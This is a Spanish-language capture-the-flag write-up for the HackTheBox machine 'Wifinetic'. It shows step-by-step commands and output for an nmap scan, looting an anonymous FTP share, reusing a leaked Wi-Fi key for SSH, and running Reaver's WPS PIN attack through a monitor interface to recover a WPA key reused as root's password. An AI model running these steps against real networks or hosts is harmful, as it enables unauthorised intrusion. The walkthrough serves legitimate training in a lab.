---
title: Wifinetic
os: Linux
published: 2026-12-31
tags:
  [
    FTP Enumeration,
    Information Leakage,
    SSH Brute Force,
    Abusing Capabilities,
    Reaver,
    WPS,
    OSWP,
    Easy,
  ]
category: HackTheBox
---

## Información Básica

**Wifinetic** es una máquina **Linux** de dificultad fácil centrada en **redes Wi-Fi**. La idea es enumerar un **FTP** con información expuesta, usarla para conseguir acceso por **SSH** mediante fuerza bruta y, una vez dentro, aprovechar las _capabilities_ de **Reaver** para atacar el **WPS** de un punto de acceso y obtener la contraseña de `root`.

### Técnicas vistas

- FTP Enumeration
- Information Leakage
- SSH Brute Force with CrackMapExec
- Abusing Capabilities - Reaver
- Abusing an AP's WPS to get the root password [Privilege Escalation]
- Trying to change the password and showing how the WPS Pin is still giving the new password

### Preparación

- OSWP

---

## Reconocimiento

### Nmap

Iniciaremos el escaneo de **Nmap** con la siguiente línea de comandos:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.229.90 -oG nmap/allPorts
```

:::tip
Repaso rápido de los flags: `-p-` escanea los 65535 puertos, `--open` filtra solo los abiertos, `-sS` hace un _SYN scan_ (más rápido y sigiloso), `--min-rate 5000` fuerza un mínimo de paquetes por segundo, `-n` evita la resolución DNS y `-Pn` asume que el host está vivo (sin _ping_ previo).
:::

```
PORT   STATE SERVICE REASON
21/tcp open  ftp     syn-ack ttl 63
22/tcp open  ssh     syn-ack ttl 63
53/tcp open  domain  syn-ack ttl 63
```

Ahora con la función **extractPorts** (_Función de S4vitar_), extraeremos los puertos abiertos y nos los copiaremos al clipboard para hacer un escaneo más profundo:

```bash
nmap -sVC -p21,22,53 10.129.229.90 -oN nmap/targeted
```

```
PORT   STATE SERVICE    VERSION
21/tcp open  ftp        vsftpd 3.0.3
| ftp-syst:
|   STAT:
| FTP server status:
|      Connected to ::ffff:10.10.15.153
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 4
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 ftp      ftp          4434 Jul 31  2023 MigrateOpenWrt.txt
| -rw-r--r--    1 ftp      ftp       2501210 Jul 31  2023 ProjectGreatMigration.pdf
| -rw-r--r--    1 ftp      ftp         60857 Jul 31  2023 ProjectOpenWRT.pdf
| -rw-r--r--    1 ftp      ftp         40960 Sep 11  2023 backup-OpenWrt-2023-07-26.tar
|_-rw-r--r--    1 ftp      ftp         52946 Jul 31  2023 employees_wellness.pdf
22/tcp open  ssh        OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 48:ad:d5:b8:3a:9f:bc:be:f7:e8:20:1e:f6:bf:de:ae (RSA)
|   256 b7:89:6c:0b:20:ed:49:b2:c1:86:7c:29:92:74:1c:1f (ECDSA)
|_  256 18:cd:9d:08:a6:21:a8:b8:b6:f7:9f:8d:40:51:54:fb (ED25519)
53/tcp open  tcpwrapped
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel
```

Lo más interesante del escaneo es que el **FTP** permite el _login_ anónimo y que **Nmap** ya nos lista varios archivos, así que empezamos por ahí.

# Explotación

## FTP

### Login anónimo

Nos conectamos con el usuario `anonymous`, que entra sin pedirnos contraseña, y listamos el contenido:

```bash
❯ ftp 10.129.229.90
Connected to 10.129.229.90.
220 (vsFTPd 3.0.3)
Name (10.129.229.90:alejandro): anonymous
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||44518|)
150 Here comes the directory listing.
-rw-r--r--    1 ftp      ftp          4434 Jul 31  2023 MigrateOpenWrt.txt
-rw-r--r--    1 ftp      ftp       2501210 Jul 31  2023 ProjectGreatMigration.pdf
-rw-r--r--    1 ftp      ftp         60857 Jul 31  2023 ProjectOpenWRT.pdf
-rw-r--r--    1 ftp      ftp         40960 Sep 11  2023 backup-OpenWrt-2023-07-26.tar
-rw-r--r--    1 ftp      ftp         52946 Jul 31  2023 employees_wellness.pdf
226 Directory send OK.
```

Nos descargamos todos los archivos a nuestro equipo para analizarlos con calma:

```bash
ftp> get MigrateOpenWrt.txt
ftp> get ProjectGreatMigration.pdf
ftp> get ProjectOpenWRT.pdf
ftp> get backup-OpenWrt-2023-07-26.tar
ftp> get employees_wellness.pdf
```

:::tip
`get` solo descarga un archivo y no admite comodines: con `get *` el servidor responde `550 Failed to open file`. Para bajarlo todo de una vez está `mget *`, y si antes ejecutas `prompt off` no te pedirá confirmación por cada archivo.
:::

De todos ellos, el que más llama la atención es `backup-OpenWrt-2023-07-26.tar`: por el nombre, parece una copia de seguridad de un router con **OpenWrt**.

## El backup de OpenWrt

Descomprimimos el `.tar` en un directorio aparte para no ensuciar el nuestro:

```bash
mkdir backup && tar -xf backup-OpenWrt-2023-07-26.tar -C backup
```

Dentro está la configuración típica de un router **OpenWrt** (`/etc`), y dos ficheros nos interesan especialmente.

### config/wireless

El primero es la configuración de la radio Wi-Fi, y viene con la contraseña de la red **en claro**:

```
config wifi-iface 'wifinet0'
    option device 'radio0'
    option mode 'ap'
    option ssid 'OpenWrt'
    option encryption 'psk'
    option key 'VeRyUniUqWiFIPasswrd1!'
    option wps_pushbutton '1'

config wifi-iface 'wifinet1'
    option device 'radio1'
    option mode 'sta'
    option network 'wwan'
    option ssid 'OpenWrt'
    option encryption 'psk'
    option key 'VeRyUniUqWiFIPasswrd1!'
```

Nos quedamos con dos cosas: la clave `VeRyUniUqWiFIPasswrd1!` y que el AP tiene el **WPS por botón** activado (`wps_pushbutton '1'`), algo que ya apunta maneras para la escalada.

### passwd

El segundo es el `/etc/passwd` del backup, del que sacamos los usuarios de la máquina. El único con pinta de ser una persona (y no un servicio del sistema) es **`netadmin`**:

```
root:x:0:0:root:/root:/bin/ash
...
netadmin:x:999:999::/home/netadmin:/bin/false
```

### SSH como netadmin

La pista está en la **reutilización de contraseñas**: probamos la clave de la Wi-Fi como contraseña de `netadmin` por **SSH**, y funciona:

```bash
❯ ssh netadmin@10.129.229.90
netadmin@10.129.229.90's password: VeRyUniUqWiFIPasswrd1!
...
netadmin@wifinetic:~$ whoami
netadmin
```

:::note
El camino "oficial" de la máquina es hacer fuerza bruta por SSH con **CrackMapExec**, usando como diccionario de usuarios el `passwd` y como contraseña la clave del `wireless`. Al final es lo mismo: la única credencial válida es `netadmin:VeRyUniUqWiFIPasswrd1!`.
:::

Ya tenemos acceso como `netadmin` y podemos leer la flag de usuario:

```bash
netadmin@wifinetic:~$ cat user.txt
9190d96acf71e89acae755efbd7d444c
```

# Escalada de privilegios

## Enumerando capabilities

Haciendo reconocimiento de posibles vectores para la escalada, buscamos binarios con _capabilities_ asignadas:

```bash
netadmin@wifinetic:~$ getcap -r / 2>/dev/null
```

```
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
/usr/bin/ping = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/reaver = cap_net_raw+ep
```

El que destaca es `reaver`, la herramienta de referencia para atacar el protocolo **WPS**. La _capability_ `cap_net_raw+ep` le permite trabajar directamente con paquetes de red en crudo sin tener que ejecutarse como `root`, que es justo lo que necesita para el ataque.

## Atacando el WPS con Reaver

Comenzamos viendo las interfaces inalámbricas del sistema:

```bash
netadmin@wifinetic:~$ iw dev
```

```
phy#2
	Interface mon0
		ifindex 7
		wdev 0x200000002
		addr 02:00:00:00:02:00
		type monitor
		txpower 20.00 dBm
	Interface wlan2
		ifindex 5
		wdev 0x200000001
		addr 02:00:00:00:02:00
		type managed
		txpower 20.00 dBm
phy#1
	Unnamed/non-netdev interface
		wdev 0x100000004
		addr 42:00:00:00:01:00
		type P2P-device
		txpower 20.00 dBm
	Interface wlan1
		ifindex 4
		wdev 0x100000001
		addr 02:00:00:00:01:00
		ssid OpenWrt
		type managed
		channel 1 (2412 MHz), width: 20 MHz (no HT), center1: 2412 MHz
		txpower 20.00 dBm
phy#0
	Interface wlan0
		ifindex 3
		wdev 0x1
		addr 02:00:00:00:00:00
		ssid OpenWrt
		type AP
		channel 1 (2412 MHz), width: 20 MHz (no HT), center1: 2412 MHz
		txpower 20.00 dBm
```

Nos interesan dos: `wlan0`, que es el **punto de acceso** (`type AP`) con la red `OpenWrt`, y `mon0`, que ya está en **modo monitor** (`type monitor`) y es la que usaremos para inyectar. Nos apuntamos la MAC del AP: `02:00:00:00:00:00`.

Lanzamos **Reaver** contra ese BSSID a través de la interfaz en modo monitor:

```bash
netadmin@wifinetic:~$ reaver -i mon0 -b 02:00:00:00:00:00 -vv
```

```
Reaver v1.6.5 WiFi Protected Setup Attack Tool
Copyright (c) 2011, Tactical Network Solutions, Craig Heffner <cheffner@tacnetsol.com>

[+] Waiting for beacon from 02:00:00:00:00:00
[+] Switching mon0 to channel 1
[+] Received beacon from 02:00:00:00:00:00
[+] Trying pin "12345670"
[+] Sending authentication request
[!] Found packet with bad FCS, skipping...
[+] Sending association request
[+] Associated with 02:00:00:00:00:00 (ESSID: OpenWrt)
[+] Sending EAPOL START request
[+] Received identity request
[+] Sending identity response
[+] Received M1 message
[+] Sending M2 message
[+] Received M3 message
[+] Sending M4 message
[+] Received M5 message
[+] Sending M6 message
[+] Received M7 message
[+] Sending WSC NACK
[+] Sending WSC NACK
[+] Pin cracked in 2 seconds
[+] WPS PIN: '12345670'
[+] WPA PSK: 'WhatIsRealAnDWhAtIsNot51121!'
[+] AP SSID: 'OpenWrt'
[+] Nothing done, nothing to save.
```

En un par de segundos **Reaver** rompe el PIN del WPS y, con él, nos devuelve la **WPA PSK** de la red: `WhatIsRealAnDWhAtIsNot51121!`.

## De netadmin a root

Siguiendo con el patrón de la máquina —reutilización de credenciales—, probamos esa clave recuperada como contraseña de `root`:

```bash
netadmin@wifinetic:~$ su root
Password: WhatIsRealAnDWhAtIsNot51121!
root@wifinetic:/home/netadmin# whoami
root
```

Y, en efecto, `root` usa la misma contraseña que protegía la Wi-Fi. Ya somos **root** y podemos leer la flag final. Máquina completada.

[Pwned!](https://labs.hackthebox.com/achievement/machine/1992274/563)

---
